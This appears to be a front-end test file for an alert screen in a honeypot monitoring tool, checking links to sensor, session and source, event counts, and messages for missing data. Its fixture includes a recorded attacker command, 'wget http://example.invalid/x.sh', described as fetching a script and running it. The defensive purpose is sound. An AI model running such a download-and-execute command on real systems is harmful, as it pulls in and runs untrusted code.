// @vitest-environment jsdom
// The first screen of an alert (APIARY#5328), drawn from example answers: it
// names the sensor, session and source and links them as the backend says,
// shows the recorded line, and says why a part is empty.
import { afterEach, describe, expect, it, vi } from 'vitest'
import type * as Router from '@tanstack/react-router'
import { cleanup, render, screen } from '@testing-library/react'
import type { AlertFinding } from '#/data/contracts/findings'
import findings from '#/data/__fixtures__/wire-findings.json'
import { AlertMembers } from './AlertMembers'
import { AlertOverview } from './AlertOverview'

vi.mock('@tanstack/react-router', async (original) => ({
  ...(await original<typeof Router>()),
  useNavigate: () => () => {},
}))

afterEach(cleanup)

const alert = findings.alert as AlertFinding

const hrefs = () =>
  screen.getAllByRole('link').map((a) => a.getAttribute('href') ?? '')

describe('AlertOverview', () => {
  it('shows why it is an alert and links its sensor, session and source', () => {
    render(<AlertOverview alert={alert} />)
    expect(
      screen.getByText('The session fetched a file over HTTP and ran it.'),
    ).toBeTruthy()
    for (const href of [
      '/sensors/cowrie',
      '/sessions/s-example-1',
      '/sources/203.0.113.7',
      '/events/ev-1',
      '/llm-analysis/aaaa1111',
    ])
      expect(hrefs()).toContain(href)
    // Nothing leads to a bare list, and the analysis id is not a file.
    expect(hrefs()).not.toContain('/llm-analysis')
    expect(hrefs().some((h) => h.startsWith('/payloads'))).toBe(false)
  })

  it('shows the recorded line, the event count and the events it has lost', () => {
    const { container } = render(<AlertOverview alert={alert} />)
    expect(
      [...container.querySelectorAll('code')].some((code) =>
        code.textContent.includes('wget http://example.invalid/x.sh'),
      ),
    ).toBe(true)
    expect(screen.getByText('2 of 9 events of this session')).toBeTruthy()
    expect(screen.getByText('This event is no longer stored.')).toBeTruthy()
    expect(
      screen.getByText('Some of these events are no longer stored.'),
    ).toBeTruthy()
    // The worker's passes are not a count of events.
    expect(screen.queryByText('Observed')).toBeNull()
    expect(screen.getByText(/checked this condition 26 times/)).toBeTruthy()
  })

  it('says why a part is empty, and leaves out a part the alert has not', () => {
    render(<AlertOverview alert={alert} />)
    expect(screen.getByText('The session names no file checksum.')).toBeTruthy()
    expect(screen.queryByText('Network')).toBeNull()
  })

  it('shows no event panel for an alert that is not about events', () => {
    render(
      <AlertOverview
        alert={{
          ...alert,
          events: {
            count: null,
            count_of: '',
            more: false,
            rows: [],
            href: '',
          },
          missing: [],
        }}
      />,
    )
    expect(screen.queryByText('Events')).toBeNull()
  })

  it('says where a list is shortened, in the backend’s counts', () => {
    render(
      <AlertOverview
        alert={{
          ...alert,
          events: { ...alert.events, more: true },
          counts: {
            ...alert.counts,
            sensors: { count: 14, more: true },
            sources: { count: null, more: true },
          },
        }}
      />,
    )
    expect(screen.getByText('2 of 9 events of this session')).toBeTruthy()
    expect(screen.getByText('14 in all')).toBeTruthy()
    expect(screen.getByText('and more')).toBeTruthy()
  })

  it('shows an event’s note, and no time for one that kept none', () => {
    const [first, lost] = alert.events.rows
    render(
      <AlertOverview
        alert={{
          ...alert,
          events: {
            ...alert.events,
            rows: [
              { ...first, note: 'after this run' },
              { ...lost, time: '' },
            ],
          },
        }}
      />,
    )
    expect(screen.getByText('after this run')).toBeTruthy()
    expect(screen.getByText('This event is no longer stored.')).toBeTruthy()
    expect(screen.queryByText(/unknown/i)).toBeNull()
  })

  it('keeps the record behind the alert', () => {
    render(<AlertMembers alert={alert} />)
    expect(screen.getByText('llm-analysis:flagged:aaaa1111')).toBeTruthy()
    expect(screen.getByText('checked 26 times')).toBeTruthy()
  })
})
